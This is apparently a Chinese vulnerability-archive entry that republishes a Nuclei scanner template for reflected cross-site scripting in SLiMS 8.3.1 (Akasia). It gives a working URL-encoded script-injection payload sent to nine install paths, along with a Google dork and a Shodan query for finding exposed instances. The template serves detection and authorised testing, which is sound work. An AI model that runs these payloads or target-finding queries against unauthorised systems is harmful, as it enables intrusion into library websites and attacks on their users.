---
title: 'slims-8-akasia-xss: Senayan Library Management System v8.3.1 (Akasia) - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: slims
product: slims 8 akasia
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/slims-8-akasia-xss.yaml
biupoc_url: https://poc.biu.life/ti/E2oEKQWBdttaFkwCf879dRDDF9SEbXIfOzWLCCrrXIlTmzoll9lk-owDWpJPnxhIb00YvIGAAy6t20m5NtIR-FSzqKOP3r_51Zy0O34L4MFCVb1Lm9HrLcukQVuyhs-XpkK3KEtw4Xx0VwE8
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.3
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/slims/slims8_akasia
- https://slims.web.id/web/
- https://www.clouddefense.ai/cve/2018/CVE-2018-12654
- https://scanrepeat.com/vulnerability-database/senayan-library-management-system-cross-site-scripting
---

# slims-8-akasia-xss: Senayan Library Management System v8.3.1 (Akasia) - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E2oEKQWBdttaFkwCf879dRDDF9SEbXIfOzWLCCrrXIlTmzoll9lk-owDWpJPnxhIb00YvIGAAy6t20m5NtIR-FSzqKOP3r_51Zy0O34L4MFCVb1Lm9HrLcukQVuyhs-XpkK3KEtw4Xx0VwE8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：slims 8 akasia
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SLiMS 8.3.1 (Akasia) has a `destination` parameter that is vulnerable to reflected XSS. However, ensure that the `p` parameter points to the 'member'. Additional google dork 'intext:"SLiMS 8.3.1 (Akasia)"'.

## PoC

```yaml
id: slims-8-akasia-xss

info:
  name: Senayan Library Management System v8.3.1 (Akasia) - Cross-Site Scripting
  author: nblirwn
  severity: medium
  description: |
    SLiMS 8.3.1 (Akasia) has a `destination` parameter that is vulnerable to reflected XSS. However, ensure that the `p` parameter points to the 'member'. Additional google dork 'intext:"SLiMS 8.3.1 (Akasia)"'.
  reference:
    - https://github.com/slims/slims8_akasia/issues/184
  metadata:
    verified: true
    max-request: 1
    vendor: slims
    product: senayan_library_management_system
    shodan-query: html:"SLIMS"
  tags: senayan,xss,slims,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?destination=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&p=member"
      - "{{BaseURL}}/perpustakaan/index.php?destination=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&p=member"
      - "{{BaseURL}}/slims/index.php?destination=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&p=member"
      - "{{BaseURL}}/perpustakaan/slims/index.php?destination=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&p=member"
      - "{{BaseURL}}/e-library/index.php?destination=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&p=member"
      - "{{BaseURL}}/perpus/index.php?destination=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&p=member"
      - "{{BaseURL}}/digilib/index.php?destination=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&p=member"
      - "{{BaseURL}}/akasia/index.php?destination=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&p=member"
      - "{{BaseURL}}/library/index.php?destination=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&p=member"

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        words:
          - '<script>alert(document.domain)</script>'
          - 'SLiMS'
        condition: and

      - type: word
        part: content_type
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a24867d70cfb7e8649d2a808abdaa49a0337c716227b232fe6d52ae6dfce3020022075bd49c1c8e9f28896ce4344b49274e9787bb595a4762899a08a55d267131426:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_slims-8-akasia-xss-senayan-library-management-system-v8-3-1-akasia-cross-site-scripting.yaml`](../../pocs/2025/2025_slims-8-akasia-xss-senayan-library-management-system-v8-3-1-akasia-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/slims-8-akasia-xss.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.3
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/slims/slims8_akasia
- https://slims.web.id/web/
- https://www.clouddefense.ai/cve/2018/CVE-2018-12654
- https://scanrepeat.com/vulnerability-database/senayan-library-management-system-cross-site-scripting
